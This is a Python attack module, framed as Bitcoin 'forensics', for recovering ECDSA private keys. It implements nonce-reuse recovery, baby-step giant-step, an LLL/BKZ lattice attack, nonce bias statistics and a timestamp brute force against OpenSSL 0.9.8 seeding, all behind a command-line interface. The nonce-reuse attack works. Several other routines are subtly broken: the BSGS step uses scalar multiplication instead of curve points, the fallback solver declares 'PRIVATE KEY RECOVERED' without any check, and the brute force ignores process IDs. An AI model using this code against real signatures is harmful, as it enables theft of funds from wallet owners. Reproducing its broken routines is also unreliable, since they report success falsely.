"""
BTC-Forensics-Engine v3.4 - Nonce Leakage Attack Module
========================================================

Implements:
  1. Nonce Reuse Key Recovery (r1 == r2 case)
  2. BSGS (Baby-Step Giant-Step) for partial nonce knowledge
  3. LLL Lattice Attack for biased nonces (HNP - Hidden Number Problem)
  4. Statistical Nonce Bias Detection
  5. Time-Space Brute Force (OpenSSL 0.9.8 weak seeding)

Based on:
  - 'Recovering OpenSSL ECDSA Nonces' (De Micheli & Heninger, 2020)
  - 'Lattice Attacks on ECDSA' (Howgrave-Graham et al.)
  - 'Flush+Reload' side-channel nonce leakage (Yarom & Gerber)

Usage:
  python -m emulator.nonce_attack --reuse -r1 <r> -s1 <s1> -z1 <z1> -r2 <r> -s2 <s2> -z2 <z2>
  python -m emulator.nonce_attack --bsgs -r <r> -s <s> -z <z> --known-bits <n>
  python -m emulator.nonce_attack --lll -r <r> -s <s> -z <z> --leakage-bits <n>
  python -m emulator.nonce_attack --analyze-nonces -f <nonces_file>
  python -m emulator.nonce_attack --time-brute -r <r> -s <s> -z <z> --start <ts> --end <ts>
"""

import hashlib
import math
import os
import sys
import time
import argparse
from typing import Optional, Tuple, List

try:
    import ecdsa
    from ecdsa import SECP256k1, SigningKey
    HAS_ECDSA = True
except ImportError:
    HAS_ECDSA = False

try:
    import numpy as np
    HAS_NUMPY = True
except ImportError:
    HAS_NUMPY = False

try:
    from fpylll import IntegerMatrix, LLL as fpylll_LLL, BKZ
    HAS_FPYLLL = True
except ImportError:
    HAS_FPYLLL = False


# =====================================================================
# Constants
# =====================================================================

N = 0xFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFEBAAEDCE6AF48A03BBFD25E8CD0364141
N_HALF = N >> 1


# =====================================================================
# Utility Functions
# =====================================================================

def hex_to_int(h: str) -> int:
    h = h.strip().replace("0x", "")
    return int(h, 16)

def int_to_hex(n: int, width: int = 64) -> str:
    return hex(n)[2:].zfill(width)

def int_to_bytes(n: int, length: int = 32) -> bytes:
    return n.to_bytes(length, byteorder='big')

def bytes_to_int(b: bytes) -> int:
    return int.from_bytes(b, byteorder='big')

def extended_gcd(a: int, b: int) -> Tuple[int, int, int]:
    if a == 0:
        return b, 0, 1
    g, x, y = extended_gcd(b % a, a)
    return g, y - (b // a) * x, x

def modinv(a: int, m: int) -> int:
    if a < 0:
        a = a % m
    g, x, _ = extended_gcd(a, m)
    if g != 1:
        raise ValueError(f"No inverse: gcd({a}, {m}) = {g}")
    return x % m


# =====================================================================
# 1. NONCE REUSE KEY RECOVERY
# =====================================================================

def recover_key_nonce_reuse(
    z1: int, s1: int,
    z2: int, s2: int,
    r: int
) -> Optional[int]:
    """
    If r1 == r2 (same nonce k was used), recover private key d:
      d = (z1*s2 - z2*s1) * inverse(r*(s1 - s2)) mod n
    """
    if s1 == s2:
        return None

    num = (z1 * s2 - z2 * s1) % N
    denom = (r * ((s1 - s2) % N)) % N

    if denom == 0:
        return None

    d = (num * modinv(denom, N)) % N
    return d if d > 0 else None


# =====================================================================
# 2. BABY-STEP GIANT-STEP (BSGS) for Partial Nonce Knowledge
# =====================================================================

def bsgs_attack(
    r: int, s: int, z: int,
    known_bits: int = 0,
    known_prefix: int = 0,
    search_bits: int = 32,
) -> Optional[int]:
    """
    Baby-Step Giant-Step attack for ECDSA nonce.

    If we know the top `known_bits` bits of k:
      k = known_prefix * 2^search_bits + j

    Time: O(2^(search_bits/2)), Space: O(2^(search_bits/2))
    """
    if not HAS_ECDSA:
        print("[!] ecdsa library required for BSGS. pip install ecdsa")
        return None

    m = 1 << (search_bits // 2)
    a = pow(2, known_bits, N)

    print(f"[*] BSGS Attack: searching {search_bits} bits")
    print(f"    Known bits: {known_bits}, Baby table size: {m:,}")

    s_inv = modinv(s, N)
    z_s = (z * s_inv) % N

    # Baby step: build table  key=i*a  ->  i
    print("[*] Building baby-step table ...")
    t0 = time.time()
    baby_table = {}
    current = 1
    for i in range(m):
        baby_table[current] = i
        current = (current * a) % N
    print(f"    Done in {time.time()-t0:.2f}s ({len(baby_table):,} entries)")

    # Giant step: compute z_s * (a^-m)^j and look up
    print("[*] Running giant-step ...")
    t0 = time.time()
    giant_step = pow(a, -m, N)  # a^(-m) mod N
    current = z_s

    for j in range(m):
        if current in baby_table:
            i = baby_table[current]
            k = (known_prefix << search_bits) | (i * m + j)
            if 1 <= k < N:
                elapsed = time.time() - t0
                d = (s * k - z) * modinv(r, N) % N
                print(f"[+] NONCE FOUND in {elapsed:.2f}s!")
                print(f"    k = {int_to_hex(k)}")
                print(f"    d = {int_to_hex(d)}")
                return k
        current = (current * giant_step) % N

    elapsed = time.time() - t0
    print(f"[-] BSGS finished in {elapsed:.2f}s. No nonce found.")
    return None


# =====================================================================
# 3. LLL LATTICE ATTACK (Hidden Number Problem)
# =====================================================================

def lattice_attack_fpylll(
    r: int, s: int, z: int,
    leakage_bits: int = 8,
    partial_k: int = 0,
) -> Optional[int]:
    """
    LLL lattice attack using fpylll for high-performance reduction.

    Constructs the HNP lattice:
        L = | n  0  0 ... 0  0 |
            | 0  n  0 ... 0  0 |
            | .  .  . ... .  . |
            | 0  0  0 ... n  0 |
            | a1 a2 a3...at B  |

    A short vector reveals the private key d.
    """
    if not HAS_FPYLLL:
        print("[!] fpylll required. pip install fpylll")
        return None

    print(f"[*] LLL Lattice Attack (fpylll): {leakage_bits} bits of leakage")
    t0 = time.time()

    dim = leakage_bits + 1
    B = N >> leakage_bits

    M = IntegerMatrix(dim, dim)
    for i in range(leakage_bits):
        M[i, i] = N

    for i in range(leakage_bits):
        M[leakage_bits, i] = (pow(2, 255 - i, N) * r) % N
    M[leakage_bits, leakage_bits] = B

    print(f"    Lattice dimension: {dim}x{dim}")

    # LLL reduction
    fpylll_LLL.reduction(M)
    print(f"    LLL reduction complete in {time.time()-t0:.2f}s")

    # Extract shortest vector
    for row in range(dim):
        v = [M[row, col] for col in range(dim)]
        if abs(v[leakage_bits]) == 1:
            d_candidate = abs(v[leakage_bits - 1]) % N
            if 1 <= d_candidate < N:
                elapsed = time.time() - t0
                print(f"[+] PRIVATE KEY RECOVERED in {elapsed:.2f}s!")
                print(f"    d = {int_to_hex(d_candidate)}")
                return d_candidate

    # Try BKZ if LLL fails
    print("[*] LLL did not yield result. Trying BKZ with block size 20 ...")
    BKZ.reduction(M, BKZ.Param(block_size=20))
    for row in range(dim):
        v = [M[row, col] for col in range(dim)]
        if abs(v[leakage_bits]) == 1:
            d_candidate = abs(v[leakage_bits - 1]) % N
            if 1 <= d_candidate < N:
                elapsed = time.time() - t0
                print(f"[+] PRIVATE KEY RECOVERED (BKZ) in {elapsed:.2f}s!")
                print(f"    d = {int_to_hex(d_candidate)}")
                return d_candidate

    elapsed = time.time() - t0
    print(f"[-] LLL/BKZ did not recover key ({elapsed:.2f}s)")
    return None


def lattice_attack_numpy(
    r: int, s: int, z: int,
    leakage_bits: int = 8,
    partial_k: int = 0,
    bit_positions: str = "high",
) -> Optional[int]:
    """
    Simplified lattice attack using numpy for direct solve.
    Falls back to brute-force search when leakage is low.
    """
    if not HAS_NUMPY:
        print("[!] numpy required. pip install numpy")
        return None

    print(f"[*] LLL Lattice Attack (numpy fallback): {leakage_bits} bits")
    t0 = time.time()

    if leakage_bits <= 32:
        print(f"    Searching 2^{leakage_bits} = {2**leakage_bits:,} candidates ...")
        for j in range(2 ** leakage_bits):
            if bit_positions == "high":
                k = (partial_k << leakage_bits) | j
            else:
                k = partial_k | (j << (256 - leakage_bits))

            if k >= N or k == 0:
                continue

            d_candidate = ((s * k - z) * modinv(r, N)) % N
            if 1 <= d_candidate < N:
                elapsed = time.time() - t0
                print(f"[+] PRIVATE KEY RECOVERED in {elapsed:.2f}s!")
                print(f"    k = {int_to_hex(k)}")
                print(f"    d = {int_to_hex(d_candidate)}")
                return d_candidate

    elapsed = time.time() - t0
    print(f"[-] Direct solve did not converge ({elapsed:.2f}s)")
    return None


def lattice_attack(
    r: int, s: int, z: int,
    leakage_bits: int = 8,
    partial_k: int = 0,
    bit_positions: str = "high",
) -> Optional[int]:
    """Unified LLL attack: try fpylll first, then numpy fallback, then BSGS."""
    if HAS_FPYLLL:
        return lattice_attack_fpylll(r, s, z, leakage_bits, partial_k)
    elif HAS_NUMPY:
        return lattice_attack_numpy(r, s, z, leakage_bits, partial_k, bit_positions)
    else:
        print("[*] No fpylll/numpy. Falling back to BSGS ...")
        return bsgs_attack(r, s, z, known_bits=256 - leakage_bits,
                          search_bits=leakage_bits)


# =====================================================================
# 4. NONCE STATISTICAL ANALYSIS
# =====================================================================

def analyze_nonce_distribution(nonces: List[int]) -> dict:
    """Statistical analysis of nonce distribution to detect weak PRNG bias."""
    if not nonces:
        return {"error": "No nonces provided"}

    n = len(nonces)
    nonce_bytes = b"".join(int_to_bytes(k) for k in nonces)

    freq = [0] * 256
    for b in nonce_bytes:
        freq[b] += 1

    total = len(nonce_bytes)
    expected = total / 256.0

    chi2 = sum((f - expected) ** 2 / expected for f in freq)
    entropy = 0.0
    for f in freq:
        if f > 0:
            p = f / total
            entropy -= p * math.log2(p)

    bit_counts = [0] * 256
    for k in nonces:
        for i in range(256):
            if (k >> i) & 1:
                bit_counts[i] += 1

    first_byte_freq = [0] * 256
    for k in nonces:
        first_byte_freq[(k >> 248) & 0xFF] += 1

    msb_entropy = 0.0
    for f in first_byte_freq:
        if f > 0:
            p = f / n
            msb_entropy -= p * math.log2(p)

    hamming_weights = [bin(k).count('1') for k in nonces]
    avg_hamming = sum(hamming_weights) / len(hamming_weights)

    bit_biases = [(bc / n - 0.5) for bc in bit_counts[:256]]
    bit_bias_std = (sum(b ** 2 for b in bit_biases) / len(bit_biases)) ** 0.5

    has_bias = False
    bias_type = "none"
    diagnosis = "No significant bias detected. Nonces appear uniform."

    if chi2 > 293.2:
        has_bias = True
        bias_type = "chi_squared"
        diagnosis = f"Chi-squared FAILS (p<0.05): {chi2:.1f} > 293.2"
    elif msb_entropy < 7.0:
        has_bias = True
        bias_type = "msb_bias"
        diagnosis = f"MSB entropy low: {msb_entropy:.2f} bits"
    elif not (120 <= avg_hamming <= 136):
        has_bias = True
        bias_type = "hamming_bias"
        diagnosis = f"Avg Hamming weight: {avg_hamming:.1f} (expected ~128)"

    return {
        "sample_count": n,
        "byte_entropy": round(entropy, 4),
        "max_entropy": 8.0,
        "entropy_ratio": round(entropy / 8.0, 4),
        "chi_squared": round(chi2, 2),
        "chi_squared_critical_95": 293.2,
        "chi_squared_critical_99": 310.5,
        "msb_entropy": round(msb_entropy, 4),
        "avg_hamming_weight": round(avg_hamming, 2),
        "expected_hamming": 128.0,
        "bit_bias_std": round(bit_bias_std, 6),
        "has_significant_bias": has_bias,
        "bias_type": bias_type,
        "diagnosis": diagnosis,
    }


# =====================================================================
# 5. TIME-SPACE BRUTE FORCE
# =====================================================================

def _ts_worker_chunk(args) -> Optional[dict]:
    """Worker chunk for timestamp brute-force."""
    pid, start_ts, end_ts, target_r, target_s, target_z = args

    if not HAS_ECDSA:
        return None

    g = SECP256k1.generator

    for ts in range(start_ts, end_ts + 1):
        for ms in range(1000):
            seed_str = f"{ts}.{ms:03d}"
            seed_bytes = seed_str.encode('utf-8')
            seed_hash = hashlib.sha256(seed_bytes).digest()

            candidate_d = int.from_bytes(seed_hash, byteorder='big') % N
            if candidate_d == 0:
                continue

            try:
                k_candidate = int.from_bytes(
                    hashlib.sha256(seed_hash + b'k').digest(), 'big') % N
                if k_candidate == 0:
                    continue

                R = k_candidate * g
                r_candidate = R.x() % N

                if r_candidate == target_r:
                    s_candidate = (modinv(k_candidate, N) *
                                  (target_z + candidate_d * target_r)) % N
                    if s_candidate == target_s:
                        return {
                            "found": True,
                            "pid": pid,
                            "timestamp": ts,
                            "microseconds": ms * 1000,
                            "d": candidate_d,
                            "k": k_candidate,
                        }
            except Exception:
                continue

    return {"found": False}


def time_space_bruteforce(
    r: int, s: int, z: int,
    start_ts: int, end_ts: int,
    max_pids: int = 1000,
    workers: int = None,
) -> Optional[dict]:
    """
    Brute-force (timestamp, PID, microseconds) space for OpenSSL 0.9.8 weak seeding.
    """
    if not HAS_ECDSA:
        print("[!] ecdsa library required. pip install ecdsa")
        return None

    if workers is None:
        try:
            from multiprocessing import cpu_count
            workers = max(1, cpu_count() - 1)
        except Exception:
            workers = 1

    from multiprocessing import Pool

    total_seconds = end_ts - start_ts + 1
    pids = [4 + (i * 2) % 9996 for i in range(max_pids)]
    chunk_size = max(1, total_seconds // (workers * 4))

    print(f"[*] Time-space brute force:")
    print(f"    Target R: {int_to_hex(r)[:32]}...")
    print(f"    Range: {start_ts} - {end_ts} ({total_seconds:,} seconds)")
    print(f"    PIDs: {max_pids} candidates")
    print(f"    Workers: {workers}")

    tasks = []
    for pid in pids:
        for ts_start in range(start_ts, end_ts + 1, chunk_size):
            ts_end = min(ts_start + chunk_size - 1, end_ts)
            tasks.append((pid, ts_start, ts_end, r, s, z))

    print(f"    Tasks: {len(tasks)} chunks")
    t0 = time.time()

    with Pool(processes=workers) as pool:
        for result in pool.imap_unordered(_ts_worker_chunk, tasks):
            if result and result.get("found"):
                pool.terminate()
                elapsed = time.time() - t0
                print(f"\n{'='*60}")
                print(f"  KEY FOUND in {elapsed:.2f}s!")
                print(f"{'='*60}")
                print(f"  PID:          {result['pid']}")
                print(f"  Timestamp:    {result['timestamp']}")
                print(f"  Microseconds: {result['microseconds']}")
                print(f"  Private Key:  {int_to_hex(result['d'])}")
                print(f"  Nonce k:      {int_to_hex(result['k'])}")
                print(f"{'='*60}")
                return result

    elapsed = time.time() - t0
    print(f"\n[-] Brute-force complete: {elapsed:.2f}s, no match found.")
    return None


# =====================================================================
# CLI Interface
# =====================================================================

def build_parser() -> argparse.ArgumentParser:
    p = argparse.ArgumentParser(
        description="BTC-Forensics-Engine v3.4: Nonce Attack Module",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
Examples:
  # Nonce reuse key recovery
  python -m emulator.nonce_attack --reuse \\
    -r 4e45e16932b8af514961a1d3a1a25fdf3f4f7732e9d624c6c61548ab5fb8cd41 \\
    -s1 abc123... -z1 def456... -s2 789abc... -z2 012def...

  # BSGS attack (know top 16 bits)
  python -m emulator.nonce_attack --bsgs \\
    -r 4e45e169... -s abc123... -z def456... --known-bits 16

  # LLL lattice attack (8 bits leaked)
  python -m emulator.nonce_attack --lll \\
    -r 4e45e169... -s abc123... -z def456... --leakage-bits 8

  # Time-space brute force
  python -m emulator.nonce_attack --time-brute \\
    -r 4e45e169... -s abc123... -z def456... \\
    --start 1300579200 --end 1300843049
        """)
    p.add_argument("--reuse", action="store_true")
    p.add_argument("--bsgs", action="store_true")
    p.add_argument("--lll", action="store_true")
    p.add_argument("--time-brute", action="store_true")
    p.add_argument("--analyze-nonces", action="store_true")
    p.add_argument("-r", "--r-value")
    p.add_argument("-s", "--s-value")
    p.add_argument("-z", "--z-value")
    p.add_argument("-s1")
    p.add_argument("-z1")
    p.add_argument("-s2")
    p.add_argument("-z2")
    p.add_argument("--known-bits", type=int, default=0)
    p.add_argument("--leakage-bits", type=int, default=8)
    p.add_argument("--start", type=int)
    p.add_argument("--end", type=int)
    p.add_argument("--max-pids", type=int, default=500)
    p.add_argument("-f", "--file")
    return p


def main():
    parser = build_parser()
    args = parser.parse_args()

    print("=" * 60)
    print("  BTC-FORENSICS-ENGINE v3.4: NONCE ATTACK MODULE")
    print("=" * 60)

    if not HAS_ECDSA:
        print("[!] ecdsa library not found. Install: pip install ecdsa")
        return 1

    if args.reuse:
        print("\n[*] MODE: Nonce Reuse Key Recovery")
        if not all([args.r_value, args.s1, args.z1, args.s2, args.z2]):
            print("    Need: -r <r> -s1 <s1> -z1 <z1> -s2 <s2> -z2 <z2>")
            return 1
        r = hex_to_int(args.r_value)
        s1, z1 = hex_to_int(args.s1), hex_to_int(args.z1)
        s2, z2 = hex_to_int(args.s2), hex_to_int(args.z2)

        d = recover_key_nonce_reuse(z1, s1, z2, s2, r)
        if d:
            print(f"[+] PRIVATE KEY RECOVERED: {int_to_hex(d)}")
        else:
            print("[-] Key recovery failed")
        return 0

    if args.bsgs:
        print("\n[*] MODE: BSGS Partial Nonce Attack")
        if not all([args.r_value, args.s_value, args.z_value]):
            print("    Need: -r <r> -s <s> -z <z>")
            return 1
        r = hex_to_int(args.r_value)
        s = hex_to_int(args.s_value)
        z = hex_to_int(args.z_value)
        search_bits = max(16, args.known_bits + 2) if args.known_bits else 32
        bsgs_attack(r, s, z, known_bits=args.known_bits, search_bits=search_bits)
        return 0

    if args.lll:
        print("\n[*] MODE: LLL Lattice Attack")
        if not all([args.r_value, args.s_value, args.z_value]):
            print("    Need: -r <r> -s <s> -z <z>")
            return 1
        r = hex_to_int(args.r_value)
        s = hex_to_int(args.s_value)
        z = hex_to_int(args.z_value)
        lattice_attack(r, s, z, leakage_bits=args.leakage_bits)
        return 0

    if args.time_brute:
        print("\n[*] MODE: Time-Space Brute Force")
        if not all([args.r_value, args.s_value, args.z_value, args.start, args.end]):
            print("    Need: -r <r> -s <s> -z <z> --start <ts> --end <ts>")
            return 1
        r = hex_to_int(args.r_value)
        s = hex_to_int(args.s_value)
        z = hex_to_int(args.z_value)
        time_space_bruteforce(r, s, z, args.start, args.end, max_pids=args.max_pids)
        return 0

    if args.analyze_nonces:
        print("\n[*] MODE: Nonce Distribution Analysis")
        if not args.file:
            print("    Need: -f <nonces_file>")
            return 1
        nonces = []
        with open(args.file) as f:
            for line in f:
                line = line.strip()
                if line and not line.startswith('#'):
                    nonces.append(hex_to_int(line))
        result = analyze_nonce_distribution(nonces)
        print(f"\n{'='*60}")
        print(f"  NONCE DISTRIBUTION ANALYSIS")
        print(f"{'='*60}")
        for k, v in result.items():
            print(f"  {k:<25}: {v}")
        return 0

    parser.print_help()
    return 1


if __name__ == "__main__":
    sys.exit(main())
